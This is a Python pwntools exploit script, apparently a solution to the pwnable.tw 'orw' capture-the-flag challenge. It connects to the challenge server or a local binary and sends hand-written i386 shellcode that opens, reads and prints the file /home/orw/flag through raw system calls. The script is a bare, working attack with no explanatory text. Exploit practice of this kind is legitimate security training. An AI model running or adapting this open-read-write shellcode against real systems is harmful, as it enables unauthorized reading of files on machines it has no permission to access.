#!/usr/bin/python3

from pwn import *

exe = ELF("./orw")

context.binary = exe

s   = lambda data: p.send(data)
sa  = lambda msg, data: p.sendafter(msg, data)
sl  = lambda data: p.sendline(data)
sla = lambda msg, data: p.sendlineafter(msg, data)
sn  = lambda num: p.send(str(num).encode())
sna = lambda msg, num: p.sendafter(msg, str(num).encode())
sln = lambda num: p.sendline(str(num).encode())
slna = lambda msg, num: p.sendlineafter(msg, str(num).encode())
def GDB():
    if not args.REMOTE:
        gdb.attach(p, gdbscript='''
        b*main+66
        c
        ''')
        input()


if args.REMOTE:
    p = remote('chall.pwnable.tw', 10001)
else:
    p = process([exe.path])
GDB()
shellcode = asm(
    '''
    mov eax, 5
    push 26465
    push 1818636151
    push 1919889253
    push 1836017711
    mov ebx, esp
    xor ecx, ecx
    int 0x80

    mov ebx, eax
    mov eax, 3
    mov ecx, esp
    mov edx, 0x30
    int 0x80

    mov ecx, esp
    mov eax, 4
    mov ebx, 1
    mov edx, 0x30
    int 0x80
    ''', arch = 'i386'
)
sa(b'shellcode:', shellcode)




p.interactive()

